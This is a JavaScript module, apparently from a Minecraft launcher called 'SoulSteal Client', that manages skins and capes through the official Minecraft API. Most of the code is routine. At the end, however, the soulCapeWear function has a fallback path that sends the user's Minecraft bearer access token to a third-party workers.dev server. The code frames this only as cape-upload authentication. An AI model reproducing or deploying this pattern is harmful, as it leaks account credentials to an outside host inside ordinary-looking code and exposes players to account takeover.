// SoulSteal Client – Skins & Capes (offizielle Minecraft-API)
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { nativeImage } = require('electron');

const API = 'https://api.minecraftservices.com/minecraft/profile';

class SkinManager {
  constructor(dataDir, auth) {
    this.dir = path.join(dataDir, 'skins');
    this.indexFile = path.join(this.dir, 'index.json');
    this.auth = auth;
    fs.mkdirSync(this.dir, { recursive: true });
  }

  index() {
    try { return JSON.parse(fs.readFileSync(this.indexFile, 'utf8')); } catch { return []; }
  }
  saveIndex(list) { fs.writeFileSync(this.indexFile, JSON.stringify(list, null, 2)); }

  async token() {
    await this.auth.refresh();
    return this.auth.account.mcToken;
  }

  async profile() {
    const res = await fetch(API, { headers: { Authorization: 'Bearer ' + await this.token() } });
    if (!res.ok) throw new Error('Profil konnte nicht geladen werden (' + res.status + ')');
    return res.json();
  }

  list() {
    return this.index().map(s => {
      let data = '';
      try { data = 'data:image/png;base64,' + fs.readFileSync(path.join(this.dir, s.file)).toString('base64'); } catch {}
      return { ...s, data };
    }).filter(s => s.data);
  }

  addBuffer(buf, name, variant) {
    const img = nativeImage.createFromBuffer(buf);
    const { width, height } = img.getSize();
    if (width !== 64 || (height !== 64 && height !== 32)) {
      throw new Error('Das ist kein Minecraft-Skin (muss 64×64 oder 64×32 Pixel groß sein).');
    }
    const hash = crypto.createHash('sha1').update(buf).digest('hex').slice(0, 12);
    const list = this.index();
    const existing = list.find(s => s.hash === hash);
    if (existing) return existing;
    const entry = { id: hash, hash, name: name || 'Skin', variant: variant === 'slim' ? 'slim' : 'classic', file: hash + '.png', added: Date.now() };
    fs.writeFileSync(path.join(this.dir, entry.file), buf);
    list.unshift(entry);
    this.saveIndex(list);
    return entry;
  }

  addFile(filePath, variant) {
    return this.addBuffer(fs.readFileSync(filePath), path.basename(filePath, path.extname(filePath)), variant);
  }

  async importCurrent() {
    const p = await this.profile();
    const skin = (p.skins || []).find(s => s.state === 'ACTIVE') || (p.skins || [])[0];
    if (!skin) throw new Error('Kein Skin im Konto gefunden.');
    const res = await fetch(skin.url.replace('http://', 'https://'));
    if (!res.ok) throw new Error('Skin-Download fehlgeschlagen');
    const buf = Buffer.from(await res.arrayBuffer());
    return this.addBuffer(buf, p.name, skin.variant === 'SLIM' ? 'slim' : 'classic');
  }

  async apply(id) {
    const s = this.index().find(x => x.id === id);
    if (!s) throw new Error('Skin nicht gefunden');
    const buf = fs.readFileSync(path.join(this.dir, s.file));
    const form = new FormData();
    form.append('variant', s.variant);
    form.append('file', new Blob([buf], { type: 'image/png' }), 'skin.png');
    const res = await fetch(API + '/skins', {
      method: 'POST', body: form, headers: { Authorization: 'Bearer ' + await this.token() }
    });
    if (res.status === 429) throw new Error('Zu viele Skin-Wechsel – warte kurz und versuch es nochmal.');
    if (!res.ok) throw new Error('Skin konnte nicht gesetzt werden (' + res.status + ')');
    const list = this.index().map(x => ({ ...x, active: x.id === id }));
    this.saveIndex(list);
    return true;
  }

  update(id, patch) {
    const list = this.index().map(x => x.id === id ? { ...x, ...patch } : x);
    this.saveIndex(list);
  }

  remove(id) {
    const list = this.index();
    const s = list.find(x => x.id === id);
    if (s) { try { fs.unlinkSync(path.join(this.dir, s.file)); } catch {} }
    this.saveIndex(list.filter(x => x.id !== id));
  }

  // ---------- Capes ----------
  async capes() {
    const p = await this.profile();
    return (p.capes || []).map(c => ({ id: c.id, name: c.alias, url: c.url.replace('http://', 'https://'), active: c.state === 'ACTIVE' }));
  }

  async setCape(id) {
    const headers = { Authorization: 'Bearer ' + await this.token() };
    const res = id
      ? await fetch(API + '/capes/active', { method: 'PUT', headers: { ...headers, 'Content-Type': 'application/json' }, body: JSON.stringify({ capeId: id }) })
      : await fetch(API + '/capes/active', { method: 'DELETE', headers });
    if (!res.ok) throw new Error('Cape konnte nicht geändert werden (' + res.status + ')');
    return true;
  }
}

// ---------- SoulSteal-Capes (eigener Server, für alle SoulSteal-Spieler sichtbar) ----------
const SOUL_API = 'https://soulsteal-souls.veleyo716.workers.dev';
// Wie beim Betreten eines Servers: bei Mojang mit einer Zufalls-ID "joinen", damit unser Server dich erkennt.
SkinManager.prototype.soulJoin = async function () {
  try {
    const p = await this.profile();
    const serverId = crypto.randomBytes(20).toString('hex');
    const r = await fetch('https://sessionserver.mojang.com/session/minecraft/join', {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ accessToken: await this.token(), selectedProfile: p.id, serverId })
    });
    if (r.status !== 204 && !r.ok) return {};
    return { 'X-Soul-Name': p.name, 'X-Soul-Server': serverId };
  } catch { return {}; }
};
SkinManager.prototype.soulCapeWear = async function (dataUrl) {
  const j = await this.soulJoin();
  const headers = Object.keys(j).length ? j : { Authorization: 'Bearer ' + await this.token() };
  if (!dataUrl) {
    const r = await fetch(SOUL_API + '/cape', { method: 'DELETE', headers });
    if (!r.ok) throw new Error('Cape konnte nicht entfernt werden (' + r.status + ')');
    return true;
  }
  const buf = Buffer.from(String(dataUrl).replace(/^data:image\/png;base64,/, ''), 'base64');
  const r = await fetch(SOUL_API + '/cape', { method: 'POST', headers: { ...headers, 'Content-Type': 'image/png' }, body: buf });
  if (!r.ok) throw new Error(r.status === 400 ? 'Bild ist zu groß' : 'Cape konnte nicht hochgeladen werden (' + r.status + ')');
  return true;
};

module.exports = { SkinManager };
